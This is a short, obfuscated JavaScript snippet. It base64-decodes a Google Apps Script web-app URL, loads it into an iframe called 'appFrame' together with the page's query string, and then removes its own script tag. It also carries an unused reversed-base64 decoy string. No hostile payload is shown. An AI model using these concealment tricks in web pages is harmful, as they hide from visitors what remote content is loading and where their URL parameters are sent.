(function() {

  const _rev = "==gcvRXYv9mcoUGdpR3c5JWL1J3b0N2b0R3Zu9mchN3c5JWL1J3b0N2b0R3Zu9mchN3c5JWL1J3b0N2b0R3Zu9mchN3c5JWL";
  
 
  const _p = [
    "aHR0cHM6Ly9zY3JpcHQuZ29vZ2xlLmNvbS9tYWNyb3Mvcy8=",
    "QUtmeWNid3BOSlhBSERYR2lWRjNMdzhXa2l1MkdHS3l2SldDNnlkOEM1WVNYYk9JNTBXZTNndjVTeFdqYTlDb0JfR2pneFA2WEE=",
    "L2V4ZWM="
  ];

  const _url = atob(_p[0]) + atob(_p[1]) + atob(_p[2]);
  const _frame = document.getElementById("appFrame");
  
  if (_frame) {
    _frame.src = _url + window.location.search;
    if (document.currentScript) {
      document.currentScript.remove();
    }
  }
})();
